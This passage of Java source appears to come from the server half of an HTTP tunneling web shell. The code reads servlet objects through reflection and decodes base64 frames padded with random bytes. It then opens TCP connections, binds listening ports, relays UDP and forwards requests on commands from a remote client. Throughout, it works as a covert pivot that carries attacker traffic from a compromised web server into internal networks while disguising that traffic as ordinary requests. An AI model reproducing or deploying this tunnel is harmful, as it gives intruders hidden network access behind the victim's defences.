            int PORT          = 7;
            int REDIRECTURL   = 8;
            int FORCEREDIRECT = 9;
            int UDPFRAG       = 10;
            int DATACOMP      = 11;
            int READBUFOPT    = 12;
            int MAXREADOPT    = 13;
            int UDPFRAGOPT    = 14;
            int HALFCLOSEOPT  = 15;
            int CLIENTCOMPOPT = 16;
            int SERVERCOMPOPT = 17;
            int CLIENTLIMITOPT = 18;
            int SERVERLIMITOPT = 19;
            int UDPTIMEOUTOPT = 20;
            int MODEOPT        = 21;
            int MODES         = 22;


            Writer out = (Writer) invokeMethod(response, "getWriter", new Object[0]);
            PushbackInputStream requestInput = new PushbackInputStream((InputStream) invokeMethod(request, "getInputStream", new Object[0]), MAX_STREAM_FRAME_SIZE + 8);
            Object[] firstStreamInfo = tryReadInitialStreamFrame(requestInput, new Integer(BLV_L_OFFSET));
            if (firstStreamInfo != null) {
                handleFullDuplex(requestInput, out, firstStreamInfo, DATA, CMD, STATUS, ERROR, IP, PORT, UDPFRAG, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE, UDPMAXSIZE, BLV_L_OFFSET);
                out.close();
                return false;
            }

            Object[] info  = new Object[40];
            Object[] rinfo = new Object[40];
            String requestDataHead = "";
            String requestDataTail = "";
            try {
                String inputData = "";
                ByteArrayOutputStream requestBody = new ByteArrayOutputStream();
                byte[] requestBuffer = new byte[4096];
                int requestRead;
                while ((requestRead = requestInput.read(requestBuffer)) != -1) {
                    if (requestBody.size() + requestRead > MAX_HTTP_BODY_SIZE) {
                        throw new IOException("HTTP request body exceeds " + MAX_HTTP_BODY_SIZE + " bytes");
                    }
                    requestBody.write(requestBuffer, 0, requestRead);
                }
                inputData = new String(requestBody.toByteArray());
                if (inputData.length() > 0) {
                    if (USE_REQUEST_TEMPLATE == 1) {
                        requestDataHead = inputData.substring(0, START_INDEX);
                        requestDataTail = inputData.substring(inputData.length() - END_INDEX, inputData.length());

                        inputData = inputData.substring(START_INDEX);
                        inputData = inputData.substring(0, inputData.length() - END_INDEX);
                    }
                    byte[] data = b64de(inputData);
                    info = blv_decode(data, BLV_L_OFFSET);
                }
            } catch ( Exception e) {
                out.write(e.toString());
                out.flush();
                out.close();
                return false; // exit
            }

            String rUrl = (String) info[REDIRECTURL];

            if (rUrl != null) {
                String redirectMode = (String) info[MODEOPT];
                if (redirectMode != null && !redirectMode.equalsIgnoreCase("classic")) {
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = "Redirection is supported in classic mode only";
                    invokeMethod(response, "setStatus", new Object[]{HTTPCODE});
                    out.write(b64en(blv_encode(rinfo, BLV_L_OFFSET, "optimal", 1024)));
                    out.flush();
                    out.close();
                    return false;
                }
                String force = (String) info[FORCEREDIRECT];
                if (force.compareTo("TRUE") == 0 || !islocal(rUrl)){
                    info[REDIRECTURL] = null;
                    info[FORCEREDIRECT] = null;
                    invokeMethod(response, "reset", new Object[0]);
                    String method = (String) invokeMethod(request, "getMethod", new Object[0]);
                    URL u = new URL(rUrl);
                    HttpURLConnection conn = (HttpURLConnection) u.openConnection();
                    conn.setRequestMethod(method);
                    conn.setDoOutput(true);

                    conn.setConnectTimeout(30000);
                    conn.setReadTimeout(30000);

                    Enumeration enu = (Enumeration) invokeMethod(request, "getHeaderNames", new Object[0]);
                    List<String> keys = Collections.list(enu);
                    Collections.reverse(keys);
                    for (String key : keys){
                        String value = (String) invokeMethod(request, "getHeader", new Object[]{key});
                        conn.setRequestProperty(headerkey(key), value);
                    }

                    if (((int)(Integer)(invokeMethod(request, "getContentLength", new Object[0]))) != -1){
                        OutputStream output;
                        try{
                            output = conn.getOutputStream();
                        }catch(Exception e){
                            return false;
                        }

                        String newData = requestDataHead + b64en(blv_encode(info, BLV_L_OFFSET)) + requestDataTail;
                        byte[] data = newData.getBytes();
                        output.write(data, 0, data.length);
                        output.flush();
                        output.close();
                    }

                    for (String key : conn.getHeaderFields().keySet()) {
                        if (key != null && !key.equalsIgnoreCase("Content-Length") && !key.equalsIgnoreCase("Transfer-Encoding")){
                            String value = conn.getHeaderField(key);
                            invokeMethod(response, "setHeader", new Object[]{key, value});
                        }
                    }

                    InputStream hin;
                    if (conn.getResponseCode() < HttpURLConnection.HTTP_BAD_REQUEST) {
                        hin = conn.getInputStream();
                    } else {
                        hin = conn.getErrorStream();
                        if (hin == null){
                            invokeMethod(response, "setStatus", new Object[]{HTTPCODE});
                            return false;
                        }
                    }

                    int i;
                    byte[] buffer = new byte[1024];
                    ByteArrayOutputStream baos = new ByteArrayOutputStream();
                    while ((i = hin.read(buffer)) != -1) {
                        if (baos.size() + i > MAX_REDIRECT_BODY_SIZE) {
                            throw new IOException("Redirect response exceeds " + MAX_REDIRECT_BODY_SIZE + " bytes");
                        }
                        byte[] data = new byte[i];
                        System.arraycopy(buffer, 0, data, 0, i);
                        baos.write(data);
                    }
                    String responseBody = baos.toString();
                    invokeMethod(response, "addHeader", new Object[]{"Content-Length", Integer.toString(responseBody.length())});
                    invokeMethod(response, "setStatus", new Object[]{conn.getResponseCode()});
                    out.write(responseBody.trim());
                    out.flush();
                    out.close();

                    if ( true ) return false; // exit
                }
            }
            invokeMethod(response, "resetBuffer", new Object[0]);
            invokeMethod(response, "setStatus", new Object[]{HTTPCODE});
            String cmd = (String) info[CMD];
            if (cmd != null) {
                String mark = (String) info[MARK];
                touchSession(mark);
                if (cmd.compareTo("CAPS") == 0) {
                    rinfo[STATUS] = "OK";
                    rinfo[MODES] = "classic,half,full";
                } else if (cmd.compareTo("PROBE") == 0) {
                    rinfo[STATUS] = "OK";
                } else if (cmd.compareTo("UPDATE_SETTINGS") == 0) {
                    Object channel = sessions.get(mark);
                    if (channel != null) {
                        Object[] sessionSettings = getSettings(mark, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                        settings.put(mark, updateSettingsFromInfo(sessionSettings, info, READBUFOPT, MAXREADOPT, UDPFRAGOPT, HALFCLOSEOPT, SERVERCOMPOPT, SERVERLIMITOPT, UDPTIMEOUTOPT));
                        rinfo[STATUS] = "OK";
                    } else {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = "Session is closed";
                    }
                } else if (cmd.compareTo("CONNECT") == 0) {
                    Object reservation = prepareSession(mark, MAX_SERVER_SESSIONS);
                    if (reservation == null) {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = sessionMarkInUse(mark) ? "Session mark already in use" : "Roger server session limit reached";
                    } else {
                        SocketChannel pendingSocketChannel = null;
                        try {
                            Object[] sessionSettings = settingsFromInfo(info, READBUFOPT, MAXREADOPT, UDPFRAGOPT, HALFCLOSEOPT, SERVERCOMPOPT, SERVERLIMITOPT, UDPTIMEOUTOPT, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                            String target = (String) info[IP];
                            int port = Integer.parseInt((String) info[PORT]);
                            pendingSocketChannel = openConnectedSocketChannel(target, port, 3000);
                            if (!commitSession(mark, reservation, pendingSocketChannel, sessionSettings)) {
                                throw new IllegalStateException("Session setup cancelled");
                            }
                            rinfo[STATUS] = "OK";
                        } catch (Exception e) {
                            if (pendingSocketChannel != null) {
                                closeSessionIfCurrent(mark, pendingSocketChannel);
                            }
                            cancelSessionReservation(mark, reservation);
                            rinfo[STATUS] = "FAIL";
                            rinfo[ERROR] = e.toString();
                        }
                    }
                } else if (cmd.compareTo("BIND") == 0) {
                    Object reservation = prepareSession(mark, MAX_SERVER_SESSIONS);
                    if (reservation == null) {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = sessionMarkInUse(mark) ? "Session mark already in use" : "Roger server session limit reached";
                    } else {
                        ServerSocketChannel pendingServerChannel = null;
                        try {
                            Object[] sessionSettings = settingsFromInfo(info, READBUFOPT, MAXREADOPT, UDPFRAGOPT, HALFCLOSEOPT, SERVERCOMPOPT, SERVERLIMITOPT, UDPTIMEOUTOPT, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                            String bndAddr = (String) info[IP];
                            String bndPort = (String) info[PORT];
                            pendingServerChannel = ServerSocketChannel.open();
                            pendingServerChannel.configureBlocking(false);
                            pendingServerChannel.bind(new InetSocketAddress(bndAddr, Integer.parseInt(bndPort)));
                            final ServerSocketChannel serverChannel = pendingServerChannel;
                            InetSocketAddress localAddress = (InetSocketAddress)serverChannel.getLocalAddress();
                            rinfo[STATUS] = "OK";
                            rinfo[IP] = localAddress.getAddress().getHostAddress();
                            rinfo[PORT] = String.valueOf(localAddress.getPort());
                            if (!commitSession(mark, reservation, serverChannel, sessionSettings)) {
                                throw new IllegalStateException("Session setup cancelled");
                            }
                            new Thread(() -> {
                                try {
                                    while (true) {
                                        if (sessions.get(mark) != serverChannel) {
                                            return;
                                        }
                                        SocketChannel clientChannel = serverChannel.accept();
                                        if (clientChannel == null) {
                                            try { Thread.sleep(200); } catch (InterruptedException ie) { return; }
                                            continue;
                                        }
                                        clientChannel.configureBlocking(false);
                                        if (sessions.replace(mark, serverChannel, clientChannel)) {
                                            touchSession(mark);
                                            remoteWriteClosed.put(mark, Boolean.FALSE);
                                            remoteWriteNotified.remove(mark);
                                        } else {
                                            try { clientChannel.close(); } catch (Exception ignored) {}
                                        }
                                        serverChannel.close();
                                        return;
                                    }
                                } catch (Exception e) {
                                } finally {
                                    if (sessions.get(mark) == serverChannel) {
                                        closeSessionIfCurrent(mark, serverChannel);
                                    } else {
                                        try { serverChannel.close(); } catch (Exception ignored) {}
                                    }
                                }
                            }).start();
                            pendingServerChannel = null;
                        } catch (Exception e) {
                            if (pendingServerChannel != null) {
                                closeSessionIfCurrent(mark, pendingServerChannel);
                            }
                            cancelSessionReservation(mark, reservation);
                            rinfo[STATUS] = "FAIL";
                            rinfo[ERROR] = e.toString();
                        }
                    }
                } else if (cmd.compareTo("UDP") == 0) {
                    Object reservation = prepareSession(mark, MAX_SERVER_SESSIONS);
                    if (reservation == null) {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = sessionMarkInUse(mark) ? "Session mark already in use" : "Roger server session limit reached";
                    } else {
                        DatagramChannel pendingDatagramChannel = null;
                        try {
                            Object[] sessionSettings = settingsFromInfo(info, READBUFOPT, MAXREADOPT, UDPFRAGOPT, HALFCLOSEOPT, SERVERCOMPOPT, SERVERLIMITOPT, UDPTIMEOUTOPT, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                            String target = (String) info[IP];
                            int port = Integer.parseInt((String) info[PORT]);
                            pendingDatagramChannel = openBoundDatagramChannel(target, port);
                            pendingDatagramChannel.configureBlocking(false);
                            DatagramChannel datagramChannel = pendingDatagramChannel;
                            java.util.Map<String, Object> udpSession = new java.util.HashMap<String, Object>();
                            udpSession.put("channel", datagramChannel);
                            udpSession.put("in", new java.util.HashMap<Integer, Object[]>());
                            udpSession.put("out", new java.util.LinkedList<Object[]>());
                            udpSession.put("settings", sessionSettings);
                            udpSession.put("lastActivity", new Long(System.currentTimeMillis()));
                            if (!commitSession(mark, reservation, udpSession, sessionSettings)) {
                                throw new IllegalStateException("Session setup cancelled");
                            }
                            pendingDatagramChannel = null;
                            rinfo[STATUS] = "OK";
                            rinfo[IP] = datagramChannel.socket().getLocalAddress().getHostAddress();
                            rinfo[PORT] = Integer.toString(datagramChannel.socket().getLocalPort());
                        } catch (Exception e) {
                            if (pendingDatagramChannel != null) {
                                try { pendingDatagramChannel.close(); } catch (Exception ignored) {}
                            }
                            cancelSessionReservation(mark, reservation);
                            rinfo[STATUS] = "FAIL";
                            rinfo[ERROR] = e.toString();
                        }
                    }
                } else if (cmd.compareTo("CHECK") == 0) {
                    rinfo[STATUS] = "OK";
                    Object checkSession = sessions.get(mark);
                    try {
                        if (checkSession instanceof SocketChannel) {
                            SocketChannel channel = (SocketChannel) checkSession;
                            Socket socket = channel.socket();
                            rinfo[IP] = socket.getInetAddress().getHostAddress();
                            rinfo[PORT] = Integer.toString(socket.getPort());
                        }
                    } catch (Exception e) {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = e.toString();
                        closeSessionIfCurrent(mark, checkSession);
                    }

                } else if (cmd.compareTo("DISCONNECT") == 0) {
                    closeSession(mark);
                    rinfo[STATUS] = "OK";
                } else if (cmd.compareTo("SHUT_WR") == 0) {
                    Object channel = sessions.get(mark);
                    if (channel instanceof SocketChannel) {
                        SocketChannel socketChannel = (SocketChannel)channel;
                        try {
                            shutdownTcpWrite(socketChannel);
                            rinfo[STATUS] = "OK";
                        } catch (Exception e) {
                            rinfo[STATUS] = "FAIL";
                            rinfo[ERROR] = e.toString();
                            closeSessionIfCurrent(mark, channel);
                        }
                    } else {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = "Unsupported channel type";
                    }
                } else if (cmd.compareTo("DOWNLINK") == 0) {
                    Object downlinkSession = sessions.get(mark);
                    Object[] responseSettings = getSettings(mark, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                    try {
                        long lastHeartbeat = System.currentTimeMillis();
                        long heartbeatInterval = 5000L;
                        while (true) {
                            Object[] frameInfo = new Object[40];
                            boolean closeAfterWrite = fillDownlinkFrame(frameInfo, mark, downlinkSession, DATA, CMD, STATUS, ERROR, IP, PORT, UDPFRAG, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE, UDPMAXSIZE);
                            if ("HEARTBEAT".equals(frameInfo[CMD]) && System.currentTimeMillis() - lastHeartbeat < heartbeatInterval) {
                                Thread.sleep(50);
                                continue;
                            }
                            writeStreamFrame(out, frameInfo, BLV_L_OFFSET, (String)responseSettings[4], ((Integer)responseSettings[5]).intValue());
                            if ("HEARTBEAT".equals(frameInfo[CMD])) {
                                lastHeartbeat = System.currentTimeMillis();
                            }
                            if (closeAfterWrite) {
                                break;
                            }
                            Thread.sleep(50);
                        }
                    } catch (Exception e) {
                        try {
                            Object[] frameInfo = new Object[40];
                            frameInfo[STATUS] = "FAIL";
                            frameInfo[ERROR] = e.toString();
                            writeStreamFrame(out, frameInfo, BLV_L_OFFSET, (String)responseSettings[4], ((Integer)responseSettings[5]).intValue());
                        } catch (Exception ignored) {
                        }
                    } finally {
                        closeSessionIfCurrent(mark, downlinkSession);
                        try { out.close(); } catch (Exception ignored) {}
                    }
                    return false;
                } else if (cmd.compareTo("READ") == 0){
                    Object channel = sessions.get(mark);
                    Object[] sessionSettings = getSettings(mark, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                    int sessionReadbuf = ((Integer)sessionSettings[0]).intValue();
                    int sessionMaxread = ((Integer)sessionSettings[1]).intValue();
                    int sessionUdpfrag = ((Integer)sessionSettings[2]).intValue();
                    boolean sessionHalfClose = ((Boolean)sessionSettings[3]).booleanValue();
                    int sessionUdpTimeout = ((Integer)sessionSettings[6]).intValue();
                    if (channel instanceof SocketChannel) {
                        SocketChannel socketChannel = (SocketChannel)channel;
                        try {
                            ByteBuffer buf = ByteBuffer.allocate(sessionReadbuf);
                            int bytesRead = socketChannel.read(buf);
                            int maxRead = sessionMaxread;
                            int readLen = 0;
                            ByteArrayOutputStream readData = new ByteArrayOutputStream();
                            while (bytesRead != -1){
                                byte[] block = new byte[bytesRead];
                                System.arraycopy(buf.array(), 0, block, 0, bytesRead);
                                readData.write(block);
                                ((java.nio.Buffer)buf).clear();
                                readLen += bytesRead;
                                if (bytesRead < sessionReadbuf || readLen >= maxRead) {
                                    rinfo[STATUS] = "OK";
                                    rinfo[DATA] = readData.toByteArray();
                                    break;
                                }
                                bytesRead = socketChannel.read(buf);
                            }
                            if (bytesRead == -1) {
                                if (sessionHalfClose) {
                                    remoteWriteClosed.put(mark, Boolean.TRUE);
                                    rinfo[STATUS] = "OK";
                                    rinfo[DATA] = readData.toByteArray();
                                    Boolean notified = remoteWriteNotified.get(mark);
                                    if (notified == null || !notified.booleanValue()) {
                                        remoteWriteNotified.put(mark, Boolean.TRUE);
                                        rinfo[CMD] = "SHUT_WR";
                                    }
                                } else if (readData.size() > 0) {
                                    rinfo[STATUS] = "OK";
                                    rinfo[DATA] = readData.toByteArray();
                                } else {
                                    rinfo[STATUS] = "FAIL";
                                    rinfo[ERROR] = "Session is closed";
                                    closeSessionIfCurrent(mark, channel);
                                }
                            }
                        } catch (Exception e) {
                            rinfo[STATUS] = "FAIL";
                            rinfo[ERROR] = e.toString();
                            closeSessionIfCurrent(mark, channel);
                        }
                    } else if (channel instanceof java.util.Map) {
                        java.util.Map udpSession = (java.util.Map)channel;
                        DatagramChannel datagramChannel = (DatagramChannel)udpSession.get("channel");
                        java.util.LinkedList udpOut = (java.util.LinkedList)udpSession.get("out");
                        synchronized (udpSession) {
                        try {
                            Long lastActivity = (Long)udpSession.get("lastActivity");
                            if (lastActivity != null && System.currentTimeMillis() - lastActivity.longValue() > sessionUdpTimeout * 1000L) {
                                closeSessionIfCurrent(mark, channel);
                                rinfo[STATUS] = "FAIL";
                                rinfo[ERROR] = "Session is closed";
                                Object[] responseSettings = getSettings(mark, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                                out.write(b64en(blv_encode(rinfo, BLV_L_OFFSET, (String)responseSettings[4], ((Integer)responseSettings[5]).intValue())));
                                out.flush();
                                out.close();
                                return false;
                            }
                            if (!udpOut.isEmpty()) {
                                Object[] queued = (Object[])udpOut.removeFirst();
                                InetSocketAddress inetSender = (InetSocketAddress) queued[1];
                                rinfo[IP] = inetSender.getAddress().getHostAddress();
                                rinfo[PORT] = Integer.toString(inetSender.getPort());
                                Object[] fragment = (Object[]) queued[0];
                                rinfo[DATA] = (byte[])fragment[1];
                                if (fragment[0] != null) {
                                    rinfo[UDPFRAG] = (byte[])fragment[0];
                                }
                            } else if ( datagramChannel != null ) {
                                ByteBuffer buf = ByteBuffer.allocate(65497);
                                SocketAddress clientAddress = datagramChannel.receive(buf);
                                if (clientAddress != null) {
                                    buf.flip();
                                    int bytesReceived = buf.remaining();
                                    if (bytesReceived > 0) {
                                        udpSession.put("lastActivity", new Long(System.currentTimeMillis()));
                                        byte[] packetBytes = new byte[bytesReceived];
                                        buf.get(packetBytes);
                                        InetSocketAddress inetSender = (InetSocketAddress) clientAddress;
                                        Object[][] fragments = udpFragmentPayload(packetBytes, sessionUdpfrag);
                                        for (int i = 0; i < fragments.length; i++) {
                                            udpOut.add(new Object[]{fragments[i], inetSender});
                                        }
                                        if (!udpOut.isEmpty()) {
                                            Object[] queued = (Object[])udpOut.removeFirst();
                                            rinfo[IP] = inetSender.getAddress().getHostAddress();
                                            rinfo[PORT] = Integer.toString(inetSender.getPort());
                                            Object[] fragment = (Object[]) queued[0];
                                            rinfo[DATA] = (byte[])fragment[1];
                                            if (fragment[0] != null) {
                                                rinfo[UDPFRAG] = (byte[])fragment[0];
                                            }
                                        }
                                    }
                                }
                            }
                            rinfo[STATUS] = "OK";
                        } catch (Exception e) {
                            rinfo[STATUS] = "FAIL";
                            rinfo[ERROR] = e.toString();
                            closeSessionIfCurrent(mark, channel);
                        }
                        }
                    } else {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = "Unknown channel type";
                        closeSessionIfCurrent(mark, channel);
                    }

                } else if (cmd.compareTo("FORWARD") == 0){
                    Object channel = sessions.get(mark);
                    if (channel instanceof SocketChannel) {
                        SocketChannel socketChannel = (SocketChannel)channel;
                        try {
                            byte[] writeData = (byte[]) info[DATA];
                            writeTcpData(socketChannel, writeData);

                            rinfo[STATUS] = "OK";

                        } catch (Exception e) {
                            rinfo[STATUS] = "FAIL";
                            rinfo[ERROR] = e.toString();
                            closeSessionIfCurrent(mark, channel);
                        }
                    } else if (channel instanceof java.util.Map) {
                        java.util.Map udpSession = (java.util.Map)channel;
                        synchronized (udpSession) {
                        DatagramChannel datagramChannel = (DatagramChannel)udpSession.get("channel");
                        try {
                            String target = (String) info[IP];
                            int port = Integer.parseInt((String) info[PORT]);
                            InetSocketAddress address = new InetSocketAddress(target, port);
                            byte[] writeData = (byte[]) info[DATA];
                            writeData = udpReassembleFragment((java.util.Map<Integer, Object[]>)udpSession.get("in"), writeData, (byte[]) info[UDPFRAG], UDPMAXSIZE);
                            udpSession.put("lastActivity", new Long(System.currentTimeMillis()));
                            if (writeData == null) {
                                rinfo[STATUS] = "OK";
                                Object[] sessionSettings = getSettings(mark, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                                out.write(b64en(blv_encode(rinfo, BLV_L_OFFSET, (String)sessionSettings[4], ((Integer)sessionSettings[5]).intValue())));
                                out.flush();
                                out.close();
                                return false;
                            }
                            ByteBuffer buf = ByteBuffer.wrap(writeData);
                            writeAll(datagramChannel, buf, address);

                            rinfo[STATUS] = "OK";

                        } catch (Exception e) {
                            rinfo[STATUS] = "FAIL";
                            rinfo[ERROR] = e.toString();
                            closeSessionIfCurrent(mark, channel);
                        }
                        }
                    } else {
                        rinfo[STATUS] = "FAIL";
                        rinfo[ERROR] = "Unknown channel type";
                        closeSessionIfCurrent(mark, channel);
                    }
                } else {
                    rinfo[STATUS] = "FAIL";
                    rinfo[ERROR] = "Unknown command: " + cmd;
                }
                Object[] responseSettings = getSettings(mark, READBUF, MAXREADSIZE, UDPFRAGSIZE, UDP_IDLE_TIMEOUT, HALF_CLOSE_MODE);
                out.write(b64en(blv_encode(rinfo, BLV_L_OFFSET, (String)responseSettings[4], ((Integer)responseSettings[5]).intValue())));
                out.flush();
                out.close();
            } else {
                out.write(new String(b64de(rogerHello)));
                out.flush();
                out.close();
            }
        } catch (Exception e){
        }
        return false;
    }


    public String b64en(byte[] data) {
        StringBuffer sb = new StringBuffer();
        int len = data.length;
        int i = 0;
        int b1, b2, b3;
        while (i < len) {
            b1 = data[i++] & 0xff;
            if (i == len) {
                sb.append(en[b1 >>> 2]);
                sb.append(en[(b1 & 0x3) << 4]);
                sb.append("==");
                break;
            }
            b2 = data[i++] & 0xff;
            if (i == len) {
                sb.append(en[b1 >>> 2]);
                sb.append(en[((b1 & 0x03) << 4)
                        | ((b2 & 0xf0) >>> 4)]);
                sb.append(en[(b2 & 0x0f) << 2]);
                sb.append("=");
                break;
            }
            b3 = data[i++] & 0xff;
            sb.append(en[b1 >>> 2]);
            sb.append(en[((b1 & 0x03) << 4)
                    | ((b2 & 0xf0) >>> 4)]);
            sb.append(en[((b2 & 0x0f) << 2)
                    | ((b3 & 0xc0) >>> 6)]);
            sb.append(en[b3 & 0x3f]);
        }
        return sb.toString();
    }

    public String b64enCompact(byte[] data) {
        String encoded = b64en(data);
        while (encoded.endsWith("=")) {
            encoded = encoded.substring(0, encoded.length() - 1);
        }
        return encoded;
    }

    public void writeStreamFrame(Writer out, Object[] info, Integer offset, String compressionMode, int optimalLimit) throws Exception {
        String payload = b64enCompact(blv_encode_compact(info, offset, compressionMode, optimalLimit));
        out.write(String.format("%08x", payload.length()));
        out.write(payload);
        out.flush();
    }


    public byte[] b64de(String str) {
        byte[] data = str.getBytes();
        int len = data.length;
        ByteArrayOutputStream buf = new ByteArrayOutputStream(len);
        int i = 0;
        int b1, b2, b3, b4;
        while (i < len) {
            do {
                b1 = de[data[i++]];
            } while (i < len && b1 == -1);
            if (b1 == -1) {
                break;
            }
            do {
                b2 = de[data[i++]];
            } while (i < len && b2 == -1);
            if (b2 == -1) {
                break;
            }
            buf.write((int) ((b1 << 2) | ((b2 & 0x30) >>> 4)));
            do {
                b3 = data[i++];
                if (b3 == 61) {
                    return buf.toByteArray();
                }
                b3 = de[b3];
            } while (i < len && b3 == -1);
            if (b3 == -1) {
                break;
            }
            buf.write((int) (((b2 & 0x0f) << 4) | ((b3 & 0x3c) >>> 2)));
            do {
                b4 = data[i++];
                if (b4 == 61) {
                    return buf.toByteArray();
                }
                b4 = de[b4];
            } while (i < len && b4 == -1);
            if (b4 == -1) {
                break;
            }
            buf.write((int) (((b3 & 0x03) << 6) | b4));
        }
        return buf.toByteArray();
    }


    static String headerkey(String str) throws Exception {
        String out = "";
        for (String block: str.split("-")) {
            out += block.substring(0, 1).toUpperCase() + block.substring(1);
            out += "-";
        }
        return out.substring(0, out.length() - 1);
    }


    boolean islocal(String url) throws Exception {
        String ip = (new URL(url)).getHost();
        Enumeration<NetworkInterface> nifs = NetworkInterface.getNetworkInterfaces();
        while (nifs.hasMoreElements()) {
            NetworkInterface nif = nifs.nextElement();
            Enumeration<InetAddress> addresses = nif.getInetAddresses();
            while (addresses.hasMoreElements()) {
                InetAddress addr = addresses.nextElement();
                if (addr instanceof Inet4Address)
                    if (addr.getHostAddress().equals(ip))
                        return true;
            }
        }
        return false;
    }


    public static Object[] blv_decode(byte[] data, Integer offset) {
        Object[] info = new Object[40];

        int i = 0;
        int data_len = data.length;
        int b;
        byte[] length = new byte[4];

        ByteArrayInputStream dataInput = new ByteArrayInputStream(data);

        while ( i < data_len ) {
            if (i + 5 > data_len) {
                throw new IllegalArgumentException("short BLV item");
            }
            b = dataInput.read();
            if (dataInput.read(length, 0, length.length) != length.length) {
                throw new IllegalArgumentException("short BLV length");
            }
            int l = bytesToInt(length) - offset;
            if (l < 0 || l > data_len - i - 5) {
                throw new IllegalArgumentException("invalid BLV length");
            }
            byte[] v = new byte[l];
            if (dataInput.read(v, 0, v.length) != v.length) {
                throw new IllegalArgumentException("short BLV value");
            }
            i += ( 5 + l );
            if ( b > 1 && b <= 21 && b != 10 && b != 11 ) {
                info[b] = new String(v);
            } else {
                info[b] = v;
            }
        }
        if (info[1] != null && info[11] != null) {
            try {
                info[1] = zlibDecompress((byte[]) info[1]);
            } catch(Exception e) {
            }
        }

        return info;
    }


    public static byte[] blv_encode(Object[] info, Integer offset) {
        return blv_encode(info, offset, "optimal", 1024);
    }

    public static byte[] blv_encode(Object[] info, Integer offset, String compressionMode, int optimalLimit) {
        info[0]  = randBytes(5, 20);
        info[39] = randBytes(5, 20);
        ByteArrayOutputStream buf = new ByteArrayOutputStream();
        boolean dataCompressed = false;
        for (int b = 0; b < info.length; b++) {
            if ( info[b] != null ) {
                if (b == 11) {
                    continue;
                }
                Object o = info[b];
                byte[] v;
                if ( o instanceof String ){
                    v = ( (String) o ).getBytes();
                } else {
                    v = (byte[]) o;
                }
                if (b == 1 && shouldCompressData(compressionMode, v, optimalLimit)) {
                    v = zlibCompress(v, compressionLevel(compressionMode, v.length));
                    dataCompressed = true;
                }
                buf.write(b);
                try {
                    buf.write(intToBytes(v.length + offset));
                    buf.write(v);
                }catch(Exception e) {
                }
            }
        }
        if (dataCompressed) {
            byte[] v = "1".getBytes();
            buf.write(11);
            try {
                buf.write(intToBytes(v.length + offset));
                buf.write(v);
            } catch(Exception e) {
            }
        }
        return buf.toByteArray();
    }

    public static byte[] blv_encode_compact(Object[] info, Integer offset, String compressionMode, int optimalLimit) {
        ByteArrayOutputStream buf = new ByteArrayOutputStream();
        boolean dataCompressed = false;
        for (int b = 0; b < info.length; b++) {
            if ( info[b] != null ) {
                if (b == 11) {
                    continue;
                }
                Object o = info[b];
                byte[] v;
                if ( o instanceof String ){
                    v = ( (String) o ).getBytes();
                } else {
                    v = (byte[]) o;
                }
                if (b == 1 && shouldCompressData(compressionMode, v, optimalLimit)) {
                    v = zlibCompress(v, compressionLevel(compressionMode, v.length));
                    dataCompressed = true;
                }
                buf.write(b);
                try {
                    buf.write(intToBytes(v.length + offset));
                    buf.write(v);
                }catch(Exception e) {
                }
            }
        }
        if (dataCompressed) {
            byte[] v = "1".getBytes();
            buf.write(11);
            try {
                buf.write(intToBytes(v.length + offset));
                buf.write(v);
            } catch(Exception e) {
            }
        }
        return buf.toByteArray();
    }

    public static int compressionLevel(String mode, int dataLen) {
        if ("optimal".equals(mode) || "smart".equals(mode)) return 1;
        if (dataLen <= 8192) return 1;
        if (dataLen <= 65536) return 3;
        return 6;
    }

    public static double byteEntropy(byte[] data) {
        if (data == null || data.length == 0) return 0.0;
        int[] counts = new int[256];
        for (int i = 0; i < data.length; i++) {
            counts[data[i] & 0xff] += 1;
        }
        double entropy = 0.0;
        for (int i = 0; i < counts.length; i++) {
            if (counts[i] == 0) continue;
            double probability = (double) counts[i] / (double) data.length;
            entropy -= probability * (Math.log(probability) / Math.log(2.0));
        }
        return entropy;
    }

    public static boolean shouldCompressData(String mode, byte[] data, int optimalLimit) {
        if (data == null) return false;
        if ("smart".equals(mode)) return data.length > 1024 && byteEntropy(data) < 7.5;
        if (data.length <= optimalLimit) return false;
        return "optimal".equals(mode) || "dynamic".equals(mode);
    }

    public static byte[] zlibCompress(byte[] data, int level) {
        Deflater deflater = new Deflater(level);
        try {
            deflater.setInput(data);
            deflater.finish();
            ByteArrayOutputStream output = new ByteArrayOutputStream();
            byte[] buffer = new byte[4096];
            while (!deflater.finished()) {
                int count = deflater.deflate(buffer);
                output.write(buffer, 0, count);
            }
            return output.toByteArray();
        } catch(Exception e) {
            return data;
        } finally {
            deflater.end();
        }
    }

    public static byte[] zlibDecompress(byte[] data) throws Exception {
        Inflater inflater = new Inflater();
        inflater.setInput(data);
        ByteArrayOutputStream output = new ByteArrayOutputStream();
        byte[] buffer = new byte[4096];
        while (!inflater.finished()) {
            int count = inflater.inflate(buffer);
            if (count == 0 && inflater.needsInput()) {
                break;
            }
            if (output.size() + count > MAX_RAW_DATA_SIZE) {
                inflater.end();
                throw new IOException("Decompressed DATA exceeds " + MAX_RAW_DATA_SIZE + " bytes");
            }
